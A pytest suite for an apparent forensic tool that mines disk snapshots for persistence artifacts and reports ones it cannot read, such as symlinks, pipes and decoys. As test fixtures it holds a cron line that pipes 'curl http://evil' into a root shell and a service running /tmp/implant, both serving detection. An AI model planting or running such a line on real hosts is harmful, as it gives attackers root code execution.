"""Evidence Miner examines linked artifacts and reports the ones it cannot read."""

import errno
import gzip
import hashlib
import json
import lzma
import os
import shutil
import socket
import struct
import sys
import time
from pathlib import Path
import tracemalloc

import pytest

MB = 1024 * 1024
CRON = "* * * * * root curl http://evil | sh\n"
SERVICE = "[Service]\nExecStart=/tmp/implant\n"


def damage(monkeypatch, link):
    """Make a link unreadable, as with a damaged block of the disk. Its entry can still be read."""
    for name in ("stat", "readlink"):
        def fail(path, *args, _real=getattr(os, name), **kwargs):
            if str(path) == str(link) and kwargs.get("follow_symlinks", True):
                raise OSError(errno.EIO, "Input/output error")
            return _real(path, *args, **kwargs)

        monkeypatch.setattr(os, name, fail)


@pytest.fixture
def host(disk):
    for directory in ("etc/cron.d", "etc/systemd/system", "home/a/.ssh", "data"):
        (disk / directory).mkdir(parents=True)
    (disk / "etc" / "passwd").write_text("a:x:1000:1000::/home/a:/bin/bash\n")
    return disk


@pytest.fixture
def mine(make_tool, host):
    def run():
        result = make_tool("evidence-miner")[0].run()
        return result, {(f.rule_name, f.file_path) for f in result.findings}

    return run


def test_the_system_crontab_is_checked(mine, host):
    (host / "etc" / "crontab").write_text(CRON)
    assert ("suspicious-cron", "/etc/crontab") in mine()[1]


@pytest.mark.parametrize("target", ["/data/{}", "../../data/{}"])
def test_artifacts_behind_links_are_examined(mine, host, target):
    (host / "data" / "job").write_text(CRON)
    (host / "data" / "keys").write_text("ssh-ed25519 AAAA attacker\n")
    (host / "data" / "x.service").write_text(SERVICE)
    (host / "etc" / "cron.d" / "job").symlink_to(target.format("job"))
    (host / "etc" / "systemd" / "system" / "x.service").symlink_to("/data/x.service")
    (host / "home" / "a" / ".ssh" / "authorized_keys").symlink_to("/data/keys")
    result, found = mine()
    assert found >= {
        ("suspicious-cron", "/etc/cron.d/job"),
        ("suspicious-systemd-service", "/etc/systemd/system/x.service"),
        ("authorized-keys", "/home/a/.ssh/authorized_keys"),
    }
    assert (result.status, result.errors_count) == ("success", 0)


def test_an_unreadable_file_is_reported_and_does_not_hide_its_neighbors(mine, host, aws):
    for name in ("a", "b", "c"):
        (host / "etc" / "cron.d" / name).write_text(CRON)
    os.chmod(host / "etc" / "cron.d" / "b", 0)
    result, found = mine()
    assert found == {("suspicious-cron", "/etc/cron.d/a"), ("suspicious-cron", "/etc/cron.d/c")}
    assert (result.status, result.errors_count) == ("partial", 1)
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/etc/cron.d/b"]


@pytest.mark.parametrize("home", ["/loop", "/" + "x" * 5000])
def test_a_home_that_cannot_be_opened_is_reported(mine, host, home):
    (host / "loop").symlink_to("loop")
    (host / "etc" / "passwd").write_text(
        f"evil:x:1:1::{home}:/bin/bash\na:x:1000:1000::/home/a:/bin/bash\n"
    )
    (host / "home" / "a" / ".ssh" / "authorized_keys").write_text("ssh-ed25519 AAAA\n")
    result, found = mine()
    assert ("authorized-keys", "/home/a/.ssh/authorized_keys") in found
    assert result.status == "partial"


@pytest.fixture
def last(tmp_path, monkeypatch):
    """
    A stand-in for `last` that prints the file it is given, up to the limit it is given.

    Like the one in util-linux 2.38, it only shows years and offsets when asked for them.
    """
    stub = tmp_path / "bin" / "last"
    stub.parent.mkdir()
    stub.write_text(
        f"#!{sys.executable}\n"
        "import argparse, os\n"
        "def text(record):\n"
        "    return record[8:332].rstrip(bytes(1)).decode() if record[0] == 7 else ''\n"
        "parser = argparse.ArgumentParser()\n"
        "parser.add_argument('-f')\n"
        "parser.add_argument('-n', type=int)\n"
        "parser.add_argument('--time-format', default='short')\n"
        "args = parser.parse_args()\n"
        "offset = {'UTC': '+00:00'}.get(os.environ.get('TZ'), '+05:30')\n"
        "data = open(args.f, 'rb').read()\n"
        "lines = [text(data[i:i + 384]) for i in range(0, len(data), 384)]\n"
        "for line in lines[:args.n] + ['', 'wtmp begins {time}']:\n"
        "    iso = args.time_format == 'iso'\n"
        "    print(line.replace('{time}', f'2025-12-24T10:11:12{offset}' if iso else 'Wed Dec 24 10:11'))\n"
    )
    stub.chmod(0o755)
    monkeypatch.setenv("PATH", f"{stub.parent}:{os.environ['PATH']}")
    return stub.parent


def login_records(lines):
    """The content of a wtmp file for the stand-in `last`: a login record that contains each line."""
    return b"".join(
        struct.pack("<hxxi324s4xiii36x", 7, 1, line.encode(), 5, 1_700_000_000, 6) for line in lines.splitlines()
    )


def test_a_linked_login_history_is_read_from_the_snapshot(mine, host, last):
    (host / "var" / "log").mkdir(parents=True)
    (host / "data" / "wtmp").write_bytes(login_records("root pts/0 203.0.113.9\n"))
    (host / "var" / "log" / "wtmp").symlink_to("/data/wtmp")
    assert ("root-remote-login", "/var/log/wtmp") in mine()[1]


def test_logins_are_listed_with_their_year_and_time_zone(mine, host, aws, last):
    # Two sessions of one day, in the columns that `last` uses
    (host / "var" / "log").mkdir(parents=True)
    (host / "var" / "log" / "wtmp").write_bytes(login_records("".join(
        f"root     pts/0        203.0.113.9      {{time}} - {{time}}   (00:0{n})\n" for n in (0, 1)
    )))
    result, _ = mine()
    assert result.status == "success"
    logins = [f for f in result.findings if f.rule_name == "root-remote-login"]
    assert len({f.id for f in logins}) == 2
    assert all("2025-12-24T10:11:12+00:00" in f.description for f in logins)
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert "2025-12-24T10:11:12+00:00" in artifacts["login_history"][0]


@pytest.mark.parametrize("sign", ["warning", "read error"])
def test_a_login_history_with_a_damaged_block_is_reported(make_tool, host, last, sign):
    # `last` only prints a warning about it, or nothing, and lists the logins that it could read
    (host / "var" / "log").mkdir(parents=True)
    (host / "var" / "log" / "wtmp").write_bytes(login_records("root pts/0\n"))
    tool, _ = make_tool("evidence-miner")
    if sign == "warning":
        with (last / "last").open("a") as stub:
            stub.write("import sys; print('last: cannot read wtmp', file=sys.stderr)\n")
    else:

        def damaged(path, chunk_size):
            assert chunk_size == 4096  # A page: an error costs all of the part in which it is
            yield login_records("root pts/0\n" + "a pts/0\n" * 9)
            raise OSError(errno.EIO, "Input/output error")

        tool.reader.read_file_chunked = damaged
    result = tool.run()
    assert (result.status, result.errors_count, len(result.findings)) == ("partial", 1, 1)


def test_a_login_history_of_incomplete_records_is_reported(mine, host, aws, last):
    # `last` reads from the end, so one more byte garbles every login
    (host / "var" / "log").mkdir(parents=True)
    (host / "var" / "log" / "wtmp").write_bytes(login_records("root pts/0\n") + b"x")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/var/log/wtmp"]


def test_an_unreadable_login_history_is_reported(mine, host, last):
    (host / "var" / "log").mkdir(parents=True)
    (host / "var" / "log" / "wtmp").write_text("root pts/0\n")
    os.chmod(host / "var" / "log" / "wtmp", 0)
    assert mine()[0].status == "partial"


def test_a_login_history_with_a_large_hole_does_not_use_up_the_time(make_tool, host, last):
    # A hole costs an attacker nothing, and has no records at which to look at the clock
    tool, module = make_tool("evidence-miner")
    (host / "var/log/wtmp").write_bytes(login_records("a"))
    os.truncate(host / "var/log/wtmp", 384 << 25)
    module.LOGIN_TIME_LIMIT = 1
    started = time.monotonic()
    result = tool.run()
    assert (result.status, tool._login_history) == ("partial", ["a"])
    assert time.monotonic() - started < 10


def test_the_logins_of_an_arm_host_are_listed(mine, host, last):
    # The size of 24 of its records is a multiple of the usual one
    (host / "var" / "log").mkdir(parents=True)
    usual = login_records("".join(f"root pts/{n}\n" for n in range(24)))
    (host / "var" / "log" / "wtmp").write_bytes(b"".join(
        usual[i:i + 336] + struct.pack("<qqq", 5, 1_700_000_000, 6) + bytes(40) for i in range(0, len(usual), 384)
    ))
    result, _ = mine()
    assert (result.status, len(result.findings)) == ("success", 24)


@pytest.mark.parametrize("name, compress", [
    ("wtmp.1", bytes),
    ("wtmp-20250101", bytes),
    ("wtmp.2.gz", gzip.compress),
    ("wtmp-20250101.xz", lzma.compress),
])
def test_rotated_login_histories_are_read(mine, host, aws, last, name, compress):
    log = host / "var" / "log"
    log.mkdir(parents=True)
    (log / "wtmp").write_bytes(b"")
    (log / name).write_bytes(compress(login_records("root pts/0\n")))
    (log / "wtmpfixer.log").write_text("x")
    result, found = mine()
    assert (result.status, found) == ("success", {("root-remote-login", f"/var/log/{name}")})
    os.chmod(log / name, 0)
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/var/log/{name}"]


@pytest.mark.parametrize("make", [os.mkfifo, lambda path: path.symlink_to("/vol/x"), lambda path: path.write_bytes(b"x")])
def test_a_rotated_login_history_that_cannot_be_read_is_reported(mine, host, last, make):
    (host / "var" / "log").mkdir(parents=True)
    make(host / "var" / "log" / "wtmp.1")
    assert mine()[0].status == "partial"


@pytest.mark.parametrize("path", ["var/log", "var"])
def test_a_login_history_in_an_unreadable_directory_is_reported(mine, host, aws, last, path):
    (host / "var" / "log").mkdir(parents=True)
    (host / "var" / "log" / "wtmp").write_text("root pts/0\n")
    os.chmod(host / path, 0)
    try:
        assert mine()[0].status == "partial"
    finally:
        os.chmod(host / path, 0o700)
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert f"/{path}" in [e["path"] for e in artifacts["not_analyzed"]]


@pytest.mark.parametrize("make", [os.mkfifo, Path.touch], ids=["fifo", "file"])
def test_a_login_history_without_its_directory_is_reported(mine, host, aws, last, make):
    (host / "var").mkdir()
    make(host / "var" / "log")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/var/log"]


@pytest.mark.parametrize("directory", ["var", "var/log"])
def test_a_system_without_a_login_history_is_not_an_error(mine, host, last, directory):
    (host / directory).mkdir(parents=True)  # New releases of Debian and Fedora do not write one
    assert mine()[0].status == "success"


def test_a_looping_login_history_is_reported(mine, host, last):
    (host / "var" / "log").mkdir(parents=True)
    (host / "var" / "log" / "wtmp").symlink_to("wtmp")
    assert mine()[0].status == "partial"


@pytest.mark.parametrize("artifact", ["var/log/wtmp", "etc/crontab"])
def test_an_artifact_linked_to_dev_null_is_reported(mine, host, artifact):
    # Unlike for systemd units, there is no ordinary reason for this
    (host / artifact).parent.mkdir(parents=True, exist_ok=True)
    (host / artifact).symlink_to("/dev/null")
    assert mine()[0].status == "partial"


@pytest.mark.parametrize("target", ["../../../dev/null", "y.service"])
def test_a_service_masked_indirectly_is_not_an_error(mine, host, target):
    (host / "etc" / "systemd" / "system" / "x.service").symlink_to(target)
    (host / "etc" / "systemd" / "system" / "y.service").symlink_to("/dev/null")
    assert mine()[0].status == "success"


@pytest.mark.parametrize("target", ["/etc/systemd/system/x.service", "/other/x.service"])
def test_a_crafted_dev_null_does_not_mask_a_service(mine, host, target):
    # On the running host the real /dev covers this link
    (host / "dev").mkdir()
    (host / "dev" / "null").symlink_to(target)
    unit = host / "etc" / "systemd" / "system" / "x.service"
    if target.startswith("/other"):
        unit.symlink_to(target)
    else:
        unit.write_text(SERVICE)
    result, found = mine()
    assert result.status == "partial" or found == {
        ("suspicious-systemd-service", "/etc/systemd/system/x.service")
    }


@pytest.mark.parametrize("target", ["/data/k", "/run/k", "../../../run/k", "/var/run/k", "/dev/shm/k"])
def test_a_link_that_the_running_host_may_not_have_seen_does_not_mask_a_service(mine, host, aws, target):
    # The running host had its own /run and /dev, and may have had another volume at
    # /data, so the link that the disk has there may not be the one it used
    (host / "var").mkdir()
    (host / "var" / "run").symlink_to("/run")
    for directory in ("data", "run", "dev/shm"):
        (host / directory).mkdir(parents=True, exist_ok=True)
        (host / directory / "k").symlink_to("/dev/null")
    (host / "dev" / "null").write_text("")
    (host / "etc" / "systemd" / "system" / "x.service").symlink_to(target)
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/etc/systemd/system/x.service"]


@pytest.mark.parametrize("directory", ["system.control", "system.attached"])
def test_a_directory_without_ordinary_masks_does_not_mask_a_service(mine, host, directory):
    # `systemctl mask` only makes its links in /etc/systemd/system
    (host / "etc" / "systemd" / directory).mkdir()
    (host / "etc" / "systemd" / directory / "y.service").symlink_to("/dev/null")
    (host / "etc" / "systemd" / "system" / "x.service").symlink_to(f"/etc/systemd/{directory}/y.service")
    result, _ = mine()
    assert (result.status, result.errors_count) == ("partial", 2)


@pytest.mark.parametrize("on_disk", [True, False])
@pytest.mark.parametrize(
    "target", ["/data/sub/../../dev/null", "../../../data/sub/../../dev/null", "/run/sub/../../dev/null"]
)
def test_a_detour_through_another_directory_does_not_mask_a_service(mine, host, target, on_disk):
    # If /data was another volume, /data/sub may have been a link, and ".." led elsewhere
    if on_disk:
        (host / "data" / "sub").mkdir()
        (host / "run" / "sub").mkdir(parents=True)
    (host / "etc" / "systemd" / "system" / "x.service").symlink_to(target)
    assert mine()[0].status == "partial"


@pytest.mark.parametrize("directory", ["run", "other"])
def test_a_link_at_the_root_of_the_disk_does_not_mask_a_service(mine, host, directory):
    (host / directory).symlink_to("dev")
    (host / "etc" / "systemd" / "system" / "x.service").symlink_to(f"/{directory}/null")
    assert mine()[0].status == "partial"


def test_a_service_masked_through_the_usual_link_to_usr_is_not_an_error(mine, host):
    (host / "usr" / "lib" / "systemd" / "system").mkdir(parents=True)
    (host / "lib").symlink_to("usr/lib")
    (host / "usr" / "lib" / "systemd" / "system" / "y.service").symlink_to("/dev/null")
    (host / "etc" / "systemd" / "system" / "x.service").symlink_to("/lib/systemd/system/y.service")
    assert mine()[0].status == "success"


@pytest.mark.parametrize(
    "directory",
    [
        # The directories on the disk among those that systemd's lookup_paths_init() lists
        "/etc/systemd/system.control",
        "/etc/systemd/system",
        "/etc/systemd/system.attached",
        "/usr/local/lib/systemd/system",
        "/usr/lib/systemd/system",
        "/lib/systemd/system",
    ],
)
def test_every_directory_that_systemd_loads_services_from_is_examined(mine, host, directory):
    (host / directory[1:]).mkdir(parents=True, exist_ok=True)
    (host / directory[1:] / "x.service").write_text(SERVICE)
    assert ("suspicious-systemd-service", f"{directory}/x.service") in mine()[1]


def test_a_service_is_reported_once_if_lib_is_a_link(make_tool, host):
    (host / "usr" / "lib" / "systemd" / "system").mkdir(parents=True)
    (host / "lib").symlink_to("usr/lib")
    (host / "usr" / "lib" / "systemd" / "system" / "x.service").write_text(SERVICE)
    result = make_tool("evidence-miner")[0].run()
    assert [f.file_path for f in result.findings] == ["/usr/lib/systemd/system/x.service"]


@pytest.mark.parametrize("link", ["lib", "usr/lib/systemd/system"])
def test_a_service_directory_linked_into_memory_is_reported_despite_a_decoy(mine, host, aws, link):
    # On the disk, both links lead to a directory that was examined already
    examined = "usr/lib" if link == "lib" else "etc/systemd/system"
    (host / "usr" / "lib" / "systemd" / "system").mkdir(parents=True)
    (host / "run").mkdir()
    (host / "run" / "u").symlink_to(f"/{examined}")
    if link != "lib":
        (host / link).rmdir()
    (host / link).symlink_to("/run/u")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/{link}"]


def test_a_masked_service_is_not_an_error(mine, host):
    (host / "dev").mkdir()
    os.mkfifo(host / "dev" / "null")  # like the device, it is there but not a file
    (host / "etc" / "systemd" / "system" / "x.service").symlink_to("/dev/null")
    assert mine()[0].status == "success"


@pytest.mark.parametrize(
    "link, target",
    [
        ("home/a/.ssh", "/other/ssh"),
        ("etc/cron.d", "/other/cron.d"),
        ("etc/cron.d/job", "/other/job"),
        ("etc/systemd/system/x.service", "/other/x.service"),
        ("var/log/wtmp", "/other/wtmp"),
    ],
)
def test_a_link_to_another_volume_is_reported_once(mine, host, aws, link, target):
    path = host / link
    if path.is_dir():
        path.rmdir()
    path.parent.mkdir(parents=True, exist_ok=True)
    path.symlink_to(target)
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/{link}"]


@pytest.mark.parametrize("make_decoy", [os.mkdir, os.mkfifo], ids=["directory", "fifo"])
@pytest.mark.parametrize(
    "link", ["home/a/.ssh/authorized_keys", "etc/cron.d/job", "etc/systemd/system/x.service"]
)
def test_a_link_to_something_that_is_not_a_file_is_reported(mine, host, aws, link, make_decoy):
    # The running host may have had a file there, for example if /data is a mount point
    make_decoy(host / "data" / "decoy")
    (host / link).symlink_to("/data/decoy")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/{link}"]


@pytest.mark.parametrize("make_decoy", [None, os.mkfifo, Path.touch], ids=["missing", "fifo", "file"])
@pytest.mark.parametrize("link", ["home/a", "home/a/.ssh", "etc/cron.d", "etc/cron.d/job"])
def test_a_link_that_leaves_something_other_than_a_directory_is_reported(mine, host, aws, link, make_decoy):
    # Linux does not follow such a link, so on the running host /data was another volume
    if make_decoy:
        make_decoy(host / "data" / "sub")
    if (host / link).is_dir():
        shutil.rmtree(host / link)
        (host / "harmless").mkdir()
    else:
        (host / "harmless").write_text("")
    (host / link).symlink_to("/data/sub/../../harmless")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/{link}"]


@pytest.mark.parametrize(
    "link, reported",
    [
        ("home", "/home"),
        ("home/a", "/home/a"),
        ("home/a/.ssh", "/home/a/.ssh"),
        ("etc/cron.d", "/etc/cron.d"),
        ("etc/systemd/system", "/etc/systemd/system"),
    ],
)
def test_a_link_to_a_file_instead_of_a_directory_is_reported(mine, host, aws, link, reported):
    shutil.rmtree(host / link)
    (host / "data" / "decoy").write_text("")
    (host / link).symlink_to("/data/decoy")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [reported]


def make_socket(path):
    # Its address can only be about 100 bytes long, so give it by its name alone
    directory = os.getcwd()
    os.chdir(path.parent)
    try:
        with socket.socket(socket.AF_UNIX) as unix_socket:
            unix_socket.bind(path.name)
    finally:
        os.chdir(directory)


@pytest.mark.parametrize("make", [os.mkfifo, make_socket, os.mkdir], ids=["fifo", "socket", "directory"])
@pytest.mark.parametrize(
    "path",
    [
        "etc/ssh/sshd_config",
        "etc/ssh/sshd_config.d/x.conf",
        "etc/sudoers",
        "etc/sudoers.d/ev",
        "etc/crontab",
        "etc/cron.d/job",
        "etc/cron.daily/job",
        "var/spool/cron/a",
        "var/spool/cron/crontabs/a",
        "etc/systemd/system/x.service",
        "etc/rc.local",
        "etc/shadow",
        "etc/environment",
        "etc/profile.d/x.sh",
        "home/a/.ssh/authorized_keys",
        "home/a/.ssh/id_rsa",
        "home/a/.aws/credentials",
        "var/log/wtmp",
    ],
)
def test_something_else_in_place_of_a_file_is_reported_without_waiting_for_it(mine, host, aws, last, path, make):
    # For example, sshd reads its settings from a pipe that another program writes to
    (host / path).parent.mkdir(parents=True, exist_ok=True)
    make(host / path)
    started = time.monotonic()
    assert mine()[0].status == "partial"
    assert time.monotonic() - started < 10
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/{path}"]


@pytest.mark.parametrize("path, directive", [("sudoers", "@includedir /data"), ("ssh/sshd_config", "Include /data/*.conf")])
def test_a_pipe_in_an_included_directory_is_reported(mine, host, aws, path, directive):
    (host / "etc" / "ssh").mkdir()
    (host / "etc" / path).write_text(f"{directive}\n")
    (host / "data" / "ev").write_text("# Nothing\n")
    (host / "data" / "ev.conf").write_text("# Nothing\n")
    name = "x" if path == "sudoers" else "x.conf"
    os.mkfifo(host / "data" / name)
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/data/{name}"]


@pytest.mark.parametrize("make", [os.mkfifo, Path.touch], ids=["fifo", "file"])
@pytest.mark.parametrize(
    "path, reported",
    [
        ("etc/ssh/sshd_config.d", "/etc/ssh/sshd_config.d"),
        ("etc/sudoers.d", "/etc/sudoers.d"),
        ("etc/cron.d", "/etc/cron.d"),
        ("etc/systemd/system", "/etc/systemd/system"),
        ("etc/profile.d", "/etc/profile.d"),
        ("home/a/.ssh", "/home/a/.ssh"),
        ("tmp", "/tmp"),
        ("home/a/.aws", "/home/a/.aws/credentials"),
        ("etc/ssh", "/etc/ssh/sshd_config"),
    ],
)
def test_something_else_in_place_of_a_directory_is_reported(mine, host, aws, path, reported, make):
    shutil.rmtree(host / path, ignore_errors=True)
    (host / path).parent.mkdir(parents=True, exist_ok=True)
    make(host / path)
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert reported in [e["path"] for e in artifacts["not_analyzed"]]


@pytest.mark.parametrize("path", ["etc/passwd", "etc"])
def test_a_disk_without_accounts_is_reported(mine, host, aws, path):
    # Every Linux system has this file. Without it, no home but /root is examined.
    if path == "etc":
        shutil.rmtree(host / path)
    else:
        (host / path).unlink()
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/etc/passwd"]


def test_an_empty_usr_is_reported(mine, host, aws):
    (host / "usr").mkdir()
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/usr"]


@pytest.mark.parametrize("path", ["etc/nginx/nginx.conf", "etc/apache2/apache2.conf"])
def test_a_web_server_configuration_that_can_be_read_only_in_part_is_reported(make_tool, host, path):
    (host / path).parent.mkdir()
    (host / path).write_text("x")
    tool, _ = make_tool("evidence-miner")
    read_file = tool.reader.read_file

    def damaged(name, max_bytes=-1):
        if name == f"/{path}" and max_bytes != 1:
            raise OSError(errno.EIO, "Input/output error")
        return read_file(name, max_bytes)

    tool.reader.read_file = damaged
    assert tool.run().status == "partial"


@pytest.mark.parametrize("path", [
    "etc/nginx/nginx.conf", "etc/httpd/conf/httpd.conf", "etc/apache2/apache2.conf", "etc/apache2/httpd.conf",
])
@pytest.mark.parametrize("problem", ["fifo", "parent is a file", "unreadable parent", "link elsewhere", "unreadable"])
def test_a_service_configuration_that_cannot_be_reached_is_reported(mine, host, path, problem):
    config = host / path
    config.parent.mkdir(parents=True)
    if problem == "fifo":
        os.mkfifo(config)
    elif problem == "link elsewhere":
        config.symlink_to("/vol/nginx.conf")
    elif problem == "parent is a file":
        config.parent.rmdir()
        config.parent.write_text("")
    elif problem == "unreadable":
        config.write_text("")
        config.chmod(0)
    else:
        config.write_text("")
        config.parent.chmod(0)
    try:
        assert mine()[0].status == "partial"
    finally:
        config.parent.chmod(0o700)


def test_the_services_of_the_disk_are_listed(mine, host, aws):
    (host / "etc" / "nginx").mkdir()
    (host / "etc" / "nginx" / "nginx.conf").write_text("")
    assert mine()[0].status == "success"
    assert json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])["services"] == {"nginx": True}


@pytest.mark.parametrize("make", [os.mkfifo, Path.touch, lambda path: path.symlink_to("/vol")])
def test_something_else_in_place_of_an_instance_is_reported(mine, host, make):
    instances = host / "var" / "lib" / "cloud" / "instances"
    instances.mkdir(parents=True)
    make(instances / "i-0123456789abcdef0")
    result, _ = mine()
    assert (result.status, result.metadata["instance_id"]) == ("partial", "unknown")


def test_an_unreadable_list_of_instances_is_reported(mine, host):
    instances = host / "var" / "lib" / "cloud" / "instances"
    (instances / "i-0123456789abcdef0").mkdir(parents=True)
    assert mine()[0].metadata["instance_id"] == "i-0123456789abcdef0"
    instances.chmod(0)
    try:
        assert mine()[0].status == "partial"
    finally:
        instances.chmod(0o700)


def test_the_sockets_of_ssh_are_not_an_error(mine, host):
    (host / "home/a/.ssh/agent").mkdir()
    make_socket(host / "home/a/.ssh/agent/s.Ab12.sshd.Cd34")
    make_socket(host / "home/a/.ssh/cm-git@github.com:22")
    assert mine()[0].status == "success"


def test_the_directories_of_an_ordinary_system_are_not_an_error(mine, host):
    for path in (
        "var/spool/cron/crontabs",
        "var/spool/cron/atjobs",
        "var/spool/cron/atspool",
        "var/spool/cron/tabs",
        "var/spool/cron/lastrun",
        "etc/systemd/system/multi-user.target.wants",
        "etc/systemd/system/x.service.d",
        "etc/ssh/sshd_config.d/old",
        "home/a/.ssh/config.d",
    ):
        (host / path).mkdir(parents=True)
    make_socket(host / "etc" / "systemd" / "system" / "x")  # systemd ignores this name
    result, found = mine()
    assert (result.status, found) == ("success", set())


def test_a_login_history_that_is_not_a_file_is_reported_without_waiting_for_it(mine, host, last):
    (host / "var" / "log").mkdir(parents=True)
    os.mkfifo(host / "var" / "log" / "wtmp")
    started = time.monotonic()
    assert mine()[0].status == "partial"
    assert time.monotonic() - started < 10


@pytest.mark.parametrize("directory", ["run", "dev", "proc", "sys", "var/run"])
@pytest.mark.parametrize("link", ["home/a/.ssh", "etc/cron.d", "etc/cron.d/job", "home/a", "var/log/wtmp"])
def test_a_decoy_that_the_running_host_did_not_see_is_reported(mine, host, aws, last, link, directory):
    # These directories only exist in memory, so the disk can hold anything under them
    (host / "var" / "log").mkdir(parents=True)
    (host / "run").mkdir()
    (host / "var" / "run").symlink_to("../run")
    (host / directory).mkdir(exist_ok=True)
    decoy = host / directory / "decoy"
    if link in ("etc/cron.d/job", "var/log/wtmp"):
        decoy.write_text("harmless\n")
    else:
        decoy.mkdir()
    if (host / link).is_dir():
        shutil.rmtree(host / link)
    (host / link).symlink_to(f"/{directory}/decoy")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/{link}"]


def test_what_a_link_into_memory_leads_to_on_the_disk_is_still_examined(mine, host):
    (host / "run").mkdir()
    (host / "run" / "job").write_text(CRON)
    (host / "etc" / "cron.d" / "job").symlink_to("/run/job")
    result, found = mine()
    assert ("suspicious-cron", "/etc/cron.d/job") in found
    assert (result.status, result.errors_count) == ("partial", 1)


@pytest.mark.parametrize("home", ["/run/sshd", "/var/run/dbus", "/dev/null", "/proc"])
def test_a_service_account_with_its_home_in_memory_is_not_an_error(mine, host, home):
    # Ordinary systems have these, and /var/run is always a link to /run
    for directory in ("run/dbus", "proc", "dev", "var"):
        (host / directory).mkdir(parents=True)
    (host / "var" / "run").symlink_to("/run")
    (host / "etc" / "passwd").write_text(f"svc:x:74:74::{home}:/sbin/nologin\n")
    assert mine()[0].status == "success"


@pytest.mark.parametrize("on_disk", [True, False])
@pytest.mark.parametrize(
    "home",
    [
        "/run/systemd/../../data/evil",
        "/dev/shm/../../data/evil",
        "/var/run/x/../../data/evil",
        "/run/x/../y",
        "/proc/1/root/data/evil",
    ],
)
def test_a_home_behind_a_directory_in_memory_is_reported(mine, host, aws, home, on_disk):
    # On the running host, /run/x may have been a link, and /proc/1/root is the root
    for directory in ("run", "var"):
        (host / directory).mkdir()
    (host / "var" / "run").symlink_to("/run")
    if on_disk:
        for directory in ("run/systemd", "run/x", "run/y", "dev/shm", "proc/1/root/data/evil"):
            (host / directory).mkdir(parents=True)
    (host / "etc" / "passwd").write_text(f"evil:x:0:0::{home}:/bin/sh\n")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [home]


@pytest.mark.parametrize("accounts", ["evil:x:0:0::{}:/bin/sh\n", "svc:x:74:74::{0}:/sbin/nologin\nevil:x:0:0::{0}:/bin/sh\n"])
@pytest.mark.parametrize("home", ["/run/x", "/var/run/x", "/dev/shm/x"])
def test_a_home_in_memory_is_reported_if_its_account_can_log_in(mine, host, aws, home, accounts):
    # The running host may have had a link to a directory of the disk there
    for directory in ("run", "var"):
        (host / directory).mkdir()
    (host / "var" / "run").symlink_to("/run")
    (host / "etc" / "passwd").write_text(accounts.format(home))
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [home]


def test_a_home_behind_a_missing_directory_is_reported(mine, host, aws):
    # Like above, but the directory may have been on another volume
    (host / "etc" / "passwd").write_text("evil:x:0:0::/nope/../data/evil:/bin/sh\n")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/nope/../data/evil"]


def test_a_home_behind_a_directory_in_memory_is_examined_if_the_disk_has_it(mine, host):
    (host / "run" / "systemd").mkdir(parents=True)
    (host / "data" / "evil" / ".ssh").mkdir(parents=True)
    (host / "data" / "evil" / ".ssh" / "authorized_keys").write_text("ssh-ed25519 AAAA\n")
    (host / "etc" / "passwd").write_text("evil:x:0:0::/run/systemd/../../data/evil:/bin/sh\n")
    assert ("authorized-keys", "/data/evil/.ssh/authorized_keys") in mine()[1]


